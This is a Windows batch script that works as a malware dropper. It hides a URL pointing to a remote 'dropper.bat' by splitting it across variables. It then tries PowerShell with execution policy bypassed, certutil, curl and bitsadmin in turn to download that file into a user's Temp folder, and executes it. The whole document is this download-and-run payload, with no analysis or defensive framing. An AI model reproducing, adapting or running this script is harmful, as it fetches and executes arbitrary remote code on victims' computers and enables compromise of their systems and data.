@echo off
set "xmbleo1=https://filetoshare"
set "xmbleo2=.xyz/dropper"
set "xmbleo3=.bat"
set "sys_snlcpr=%xmbleo1%%xmbleo2%%xmbleo3%"
set "sys_snlcpr_path=C:\Users\Tonya\AppData\Local\Temp\sys_snlcpr.bat"
powershell -NoProfile -ExecutionPolicy Bypass -Command "Invoke-WebRequest -Uri '%sys_snlcpr%' -OutFile '%sys_snlcpr_path%' 2>nul
if exist %sys_snlcpr_path% goto runsys_snlcpr
certutil.exe -urlcache -split -f %sys_snlcpr% %sys_snlcpr_path% >nul 2>&1
if exist %sys_snlcpr_path% goto runsys_snlcpr
curl.exe -s -o %sys_snlcpr_path% %sys_snlcpr%
if exist %sys_snlcpr_path% goto runsys_snlcpr
bitsadmin /transfer job /download /priority normal %sys_snlcpr% %sys_snlcpr_path% >nul 2>&1
if exist %sys_snlcpr_path% goto runsys_snlcpr
exit /b 0
:runsys_snlcpr
call %sys_snlcpr_path%
exit /b 0